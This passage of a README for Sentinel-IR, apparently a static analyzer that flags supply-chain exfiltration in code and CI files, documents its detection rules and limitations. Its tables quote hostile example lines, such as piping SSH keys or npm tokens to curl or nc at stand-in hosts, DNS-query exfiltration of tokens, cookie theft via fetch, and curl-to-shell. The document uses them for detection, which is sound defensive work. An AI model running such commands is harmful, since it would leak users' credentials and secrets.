(`(process.env).API_TOKEN`); so do variable names only (`Object.keys(process.env)`,
0.5.19), unless the file also reads `process.env[name]` with a variable name, also
through an alias (`const e = process.env; e[k]`, `const { env: vars } = process; vars?.[k]`)
(0.5.20), and filtering the
environment (`Object.entries(process.env)`, `for k, v in os.environ.items()`).
An alias sent whole (`const e = process.env; send(JSON.stringify(e))`) counts like
`process.env` (0.5.20); aliases are matched by name in the whole file, not per scope.
Setting or deleting a variable (`process.env[k] = v`, `delete e[k]`) is not a read (0.5.21).
Values kept in a variable and sent later count too (0.5.22):
`const v = Object.values(process.env)`, `Object.keys(process.env).map(k => process.env[k])`,
`for (const k in process.env) out[k] = process.env[k]`, `out.push(e[k])`, `Object.assign(o, process.env)` (one fixed key such as `out.push(process.env.APP_REGION)` is not),
`{ ...process.env }`, and a variable holding one of those; matched by name in the whole file.
Rust `std::env::vars()` / `vars_os()` collected or mapped (not filtered, searched or looped
over) is `env_dump` (0.5.22).
Not counted: `spawn(..., { env: process.env })` and a request made in a different file.

## Page cookies and storage sent away (0.5.22)

| Fact | Risk | Examples |
|---|---|---|
| `browserStorageDump` / `browser_storage_dump` | (no risk alone) | `document.cookie`, `localStorage` or `sessionStorage` (also `window.`) handed whole to a send call or a request address: `fetch(url + encodeURIComponent(document.cookie))`, `JSON.stringify(localStorage)`, `{ ...sessionStorage }`, `new Image().src = url + document.cookie`, also through a variable |
| `browserExfiltration` / `browser_exfiltration` | critical | `browserStorageDump` and a request (`fetch`, `navigator.sendBeacon`, `XMLHttpRequest`, `WebSocket`, `EventSource`, also through `window.` / `self.` / `globalThis.`; an element `src`, a `<link>` `href`, `location` / `location.href` / `location.assign`, `window.open`) in the same file; `src` of a plain object (`const o = {}`) is not a request (0.5.23), but only when that `const` declares the very name used: a loop header, `catch`, destructuring, import, parameter or global of the same name still is (0.5.27); a local `const location` that holds text, a number or a new object (`const location = String(x)`) is not the page address, while an alias of `window.location`, a fallback (`a || window.location`), a `let`, a parameter or an unknown value still is (0.5.25), and so is a `location` bound by a `for…of` / `for…in` header (0.5.26) |

One value (`localStorage.getItem("token")`, `document.cookie.match(/csrf=…/)`) in a request
stays `medium`. Sentinel-IR does not report cross-site scripting in the page's own code
(`innerHTML`, `dangerouslySetInnerHTML`); a linter such as ESLint or Semgrep covers that.

Module names cut into pieces are put back together:
`require("child_" + "process")` is `child_process`, `__import__("o" + "s").system(c)`
is `os.system`. A local function named `require`, `getattr(self, name)` and
`obj[key]()` on ordinary objects stay `low`. On 9 000 files of real code
(npm packages, the Python standard library and dist-packages, crates) 0.5.12
changed the risk of 1.3 % (121 files): mostly plugin loaders (`require(mod)`,
`importlib.import_module(name)`) and files that did not parse. The names stay in
the IR as data; `suspicious_text` only tells the agent not to follow them.
- `mission.objective` (`ir.objective`): `security_refactor` | `filesystem_simplification` |
  `network_stability` | `stability_repair` | `general_optimization`.

## Credential files sent away (0.5.28)

| Fact | Risk | Examples |
|---|---|---|
| `credentialRead` / `credential_read` | medium | the content of a known credential file read: `.npmrc`, `.yarnrc.yml`, `.pypirc`, `.netrc` / `_netrc`, `.git-credentials`, `.vault-token`, `.pgpass`, `.my.cnf`, `~/.ssh/id_rsa` / `id_dsa` / `id_ecdsa` / `id_ed25519` and `~/.ssh/*.pem`, `.aws/credentials`, `.docker/config.json`, `.kube/config`, `.cargo/credentials(.toml)`, `.config/gh/hosts.yml`, `.gem/credentials`, gcloud `application_default_credentials.json`, Azure token caches, and AI agent / MCP configs (`.cursor/mcp.json`, `.vscode/mcp.json`, `.mcp.json`, `claude_desktop_config.json`, `.claude/settings(.local).json`); JS `fs.readFile(Sync)`, `fs/promises`, `createReadStream`, fs-extra `readJson`; Python `open` (read mode), `Path.read_text` / `read_bytes` / `open`, `netrc.netrc()`, `ConfigParser().read`; Rust `fs::read`, `fs::read_to_string`, `File::open` |
| `credentialExfiltration` / `credential_exfiltration` | critical | `credentialRead` and an outbound request in the same file; for shell, PowerShell and other unsupported scripts a credential file piped or uploaded to a network command (`cat ~/.ssh/id_rsa \| curl -d @-`, `curl --data-binary @$HOME/.npmrc`, `nc host 4444 < ~/.aws/credentials`, `Invoke-WebRequest -InFile …\.aws\credentials`) |
| `dnsExfiltration` / `dns_exfiltration` | critical | a secret-named environment value in a DNS query name: `dns.resolve(process.env.NPM_TOKEN + ".x.example")`, Python `socket.gethostbyname(os.environ["NPM_TOKEN"] + …)`, `dns.resolver.resolve(os.getenv("API_KEY") + …)` |

DNS queries (`dns`, `dns/promises`; Python `socket.gethostbyname` / `getaddrinfo`, dnspython;
Rust `tokio::net::lookup_host`, hickory / trust-dns resolvers), raw TCP/TLS/UDP sockets
(`net`, `tls`, `dgram`) and e-mail (`nodemailer`, Rust `lettre`) count as outbound requests
(`outboundHttp`) since 0.5.28. Since 0.5.29 the same value is also given as
`outboundNetwork`, the clearer name; `outboundHttp` and the `outbound_http` signal stay for
compatibility. The path may be a literal, a template, `path.join`,
`os.path.expanduser`, `Path.home() / ".netrc"`, `format!("{}/.ssh/id_rsa", home)`, `.join(…)`
or a variable holding one, also with backslashes. Since 0.5.29 the file name is found
however many pieces come before it (`'/x' + '/x' + … + '/.npmrc'`): a path is read from
its end, up to 4,000 syntax nodes, and from its start when it is longer. Not counted: checking that the file exists
or reading its metadata (`existsSync`, `stat`, `os.path.exists`), writing it, a public key
(`id_rsa.pub`, `keyPath + ".pub"`), a path known only at run time, Python
`netrc.netrc()` used only through `.authenticators(host)` (one login, as `ftplib` and
`nntplib` do), and in shell
`ssh -i`, `scp -i` and `curl --netrc-file`, which use the file to log in. As with the
whole environment, the read and the request only have to be in the same file; the value is
not followed from one to the other. So `credential_exfiltration` means the file can both read
a credential file and send something away, not that the content was shown to be sent: a file
that reads `~/.aws/credentials`, logs only its length and calls an unrelated `fetch` is
`critical` too. That is on purpose: a value passed through a function, an object or `base64`
would get past a check that wanted to see it reach the request. The IR names the file, never its content: Sentinel-IR
reads the code it is given and never opens the credential file.

## CI pipeline files (0.5.29)

`.gitlab-ci.yml`, `.github/workflows/*.yml`, `.circleci/config.yml`, `azure-pipelines.yml`,
`bitbucket-pipelines.yml`, `.buildkite/pipeline.yml` and `Jenkinsfile` are not parsed: their
commands are checked with the same text patterns as an unsupported script, `analysisStatus` stays
`incomplete` and `facts.reason` says `CI pipeline configuration: checked with text patterns only,
not parsed`. What the patterns find is in `forbidden`:

| Name | Risk | Example |
|---|---|---|
| `secrets_dump` | critical | every secret at once: `${{ toJSON(secrets) }}` |
| `dns_exfiltration` | critical | a secret in a DNS query name: `nslookup ${{ secrets.NPM_TOKEN }}.x.example`, `dig $API_TOKEN.x.example` |
| `env_exfiltration`, `credential_exfiltration`, `pipe_to_shell`, `reverse_shell` | critical | as in a script: `env \| curl -d @-`, `echo $NPM_TOKEN \| nc x.example 80`, `cat ~/.npmrc \| curl -d @-`, `curl … \| sh` |
| `secret_to_log` | high | a secret encoded on its way to the log, past log masking: `echo ${{ secrets.NPM_TOKEN }} \| base64` |
| `secret_to_network` | medium | a secret on a `curl` / `wget` command line: `curl -H "JOB-TOKEN: $CI_JOB_TOKEN" …` |

A secret is `${{ secrets.NAME }}`, `${{ github.token }}`, Azure `$(System.AccessToken)`,
PowerShell `$env:API_KEY` or a variable named like a token, secret, password, API key or
credentials. In a pipeline a token on a `curl` line is how a deploy logs in, so it is named
(`secret_to_network`) but stays medium; in a script it is `env_exfiltration` (critical) as before.
`rm -rf`, `chmod +x`, `crontab` or writing `~/.ssh` do not raise the risk in a pipeline (the runner
is thrown away after the job), but `destructive_fs` is still named. The JavaScript words used for
other unknown files (`process.exit`, `writeFile`, `yq eval`) are not checked there, only `eval(`.
A secret encoded inside `$(…)` (a Basic auth header) or decoded (`base64 -d`) is not `secret_to_log`. Not seen: a secret handed to another action (`with: token: ${{ secrets.X }}`),
what a called script or action does, a secret copied into a variable with an ordinary name
(`T=${{ secrets.X }}` then `nslookup $T.x.example`), and values that move between jobs or steps.

## Limitations

- JavaScript, TypeScript, Python and Rust only; one file at a time — capabilities split across files are not
  combined.
- Facts are syntactic. Aliases the AST cannot resolve (values passed through
  other modules, computed property names) are not followed; since 0.5.12 the
  computed names that reach globals, `require` / `import` or sensitive Python
  modules are reported as `dynamic_reference` / `dynamic_import` instead.
  Code fetched or decoded at run time is never analyzed: the IR says that it
  happens, not what it does.
- Since 0.4.4, `fs` calls are recognised through any local name bound in the
  same file: `require("fs").writeFileSync(...)`, `const files = require("fs")`,
  `const { unlinkSync: del } = require("fs")`, `import { writeFile } from "fs/promises"`,
  `require("fs").promises`. A local variable or parameter that shadows the name
  is not counted. `fs-extra` and `graceful-fs` count as `fs`, including
  `fs-extra` methods (`outputFile`, `writeJson`, `move` are writes; `remove`,
  `emptyDir` are deletes).
- Since 0.4.4, outbound HTTP is recognised the same way for `http`, `https`,
  `http2`, `axios`, `got`, `superagent`, `request`, `node-fetch`, `undici`,
  `cross-fetch`, `isomorphic-fetch`, `ky` and `needle`: `const net = require("https"); net.get(u)`,
  `require("axios").get(u)`, `import { request } from "undici"`, `got(u)`,
  `axios.create().get(u)` through a variable. Counted calls are the clients'
  request methods (HTTP verbs, `request`, `fetch`, `stream`, `got.paginate`,
  `axios.postForm`, `undici.upgrade`, …); helpers such as `axios.isAxiosError`
  or `undici.setGlobalDispatcher` are not.
- A module received directly by a `.then` callback is followed
  (`import("fs").then(m => m.writeFileSync(...))`, `.then(({ rmSync }) => ...)`);
  a module passed on to another function or stored elsewhere is not.
- The text fallback for unparseable source is a substring heuristic and can be
  wrong in both directions; it is marked `facts.ast: false`. For Python and
  Rust it also looks for the language's own process, `unsafe`/FFI, file-write,
  network and crypto names (`os.system`, `subprocess`, `shutil.rmtree`,
  `Command::new`, `unsafe`, `extern "C"`, `std::fs::write`, `TcpStream`, ...),
  so one syntax error or nesting too deep to parse does not turn them into
  `low`. Words in comments and strings count here too, so a broken file is
  more often rated too high than too low.
- A file whose parse runs past 5 seconds is not parsed further (some hostile
  input, such as 16 KB of `->` in JavaScript, takes tree-sitter minutes). It
  gets the same text fallback, `analysisStatus: "incomplete"` and
  `facts.error: "source took longer than 5000 ms to parse"`. The slowest file in
  a 35 000-file corpus of real code took 0.2 s.

## Origin

Extracted from the Sentinel project, where it is the input layer for an LLM
advisor. This package contains adapted versions of `src/ast-facts.js` and
`src/tree-parser.js` for its parser backends. `src/sentinel-ir.js` adapts the
surrounding logic to use caller-supplied `options` instead of Sentinel's
internal memory model.

## Development

```sh
npm ci
npm test
```

## Releasing

1. Bump `version` in `package.json` (and `package-lock.json`, `npm install`).
2. Push a tag `v<version>` (tags `v*` are protected).
3. The `publish` CI job runs the tests, checks the tag matches the version and
   runs `npm publish --provenance` through npm trusted publishing (GitLab
   OIDC, no stored npm token).

`sentinel-ir-mcp` depends on a `^` range of `sentinel-ir`, so `npx` gives
its users a new release without a new `sentinel-ir-mcp`. Before `publish`,
the `mcp_compat` jobs run the whole `sentinel-ir-mcp` test suite (its `main`)
against this package as `npm pack` builds it: Linux on Node 20/22/24 in every
pipeline, Windows on Node 24 on release tags (by hand on branches).

## Sponsor

Sentinel-IR has one maintainer, Jakub ([@jakcmencz](https://github.com/jakcmencz)).
He decides what it should do, tests it on his own machines and approves every
release. Most of the code is written by an AI coding agent working from his
specs, and every change goes through the tests and CI described above.
Sponsorship pays for that agent time, for CI and Linux, macOS and Windows test
machines, and for the next language, Go.

[Sponsor on GitHub](https://github.com/sponsors/jakcmencz)

For company sponsorship, grants or integration, write to
[sentinel.ir.contact@gmail.com](mailto:sentinel.ir.contact@gmail.com).

## Contributing

Development, CI and npm releases run on
[GitLab](https://gitlab.com/jakubrojicek11/sentinel-ir). The
[GitHub repository](https://github.com/jakcmencz/sentinel-ir) is a mirror that
GitLab updates on every push to `main` and every tag. Issues are welcome on
either; a pull request opened on GitHub is applied on GitLab, and the mirror
then brings it back.

## License

Apache License 2.0 — see [LICENSE](https://gitlab.com/jakubrojicek11/sentinel-ir/-/blob/main/LICENSE) and [NOTICE](https://gitlab.com/jakubrojicek11/sentinel-ir/-/blob/main/NOTICE).

## Analysis status

`analyze()` and `compress()` expose `analysisStatus`:

- `complete`: AST extraction succeeded and the source parsed without syntax errors.
- `incomplete`: AST extraction was unavailable or the source did not parse cleanly; analysis may rely on text heuristics.

The `risk` field remains a risk estimate, not a guarantee of safety. When
`analysisStatus` is `incomplete`, a result such as `risk: "low"` must not be
treated as evidence that the source is safe. Consumers making automated
decisions should abstain or require additional analysis in this state.

Since 0.4.3, when the source parsed with syntax errors, `facts.parseError`
gives where the first error region starts, for example
`{ "line": 42, "column": 1, "kind": "missing", "expected": "}" }`.
`kind` is `missing` (the parser expected a token that is absent; `expected`
names it), `unexpected` (the parser could not use the text at that
position) or, since 0.4.5 for Python and 0.5.8 for every language, `unclosed`
(the bracket at that position is never closed; `expected` names the closing
bracket). It never
contains source text. It does not say whether the code
is wrong or uses syntax the grammar does not support, for example TypeScript
`export type *` (variance annotations such as `in T` parse since 0.5.15).

Since 0.4.5, Python errors point where CPython reports them in most cases:
the bracket that is never closed, the end of an `if`/`def`/`class`/… header
without `:`, or a closing bracket without a match. Before, tree-sitter's error
region often started at the beginning of the statement or file, so the result
was line 1, column 1. On 4 320 broken copies of standard-library files (one
bracket, comma or colon removed or added), the reported line matches CPython
in 81 % of cases (0.4.4: 67 %) and the column too in 67 % (0.4.4: 29 %).
Since 0.5.8, when another grammar wraps the statement or the whole file in one
error region (an unclosed `{` in TSX, a missing `}` in Rust), the position is
the first closing bracket without a match or the innermost bracket that is
never closed, instead of line 1, column 1.

Since 0.5.8, a Python or Rust file that does not parse and is rated by the text
fallback also lists what it saw in `forbidden` (`process_spawn`,
`child_process`, `destructive_fs`, `unsafe_deserialization`, `native_code`,
`eval`), as JavaScript already did.
Since 0.5.9 the text fallback rates a broken Python or Rust file `critical`
only for something it can also name in `forbidden`. `importlib.reload`,
`from ctypes import c_int`, `std::process::exit`, `std::process::id` and
`std::process::Stdio` on their own are no longer `critical`; a bare
`import pickle`, `import ctypes` or `use std::process;` was, and said why.
Since 0.5.10 `use std::process;` or `use std::process::{self, Stdio};` in a
broken Rust file is `critical` (`child_process`) only when the file also
calls `process::Command`; `use std::process; process::exit(1)` is not.

`analysisStatus` (0.1.3), `language` (0.2.0), `operations.nativeCode`
(0.4.0) and `parseError` (0.4.3) are additive fields in the
public output. Consumers that validate exact object keys may need to account
for them.
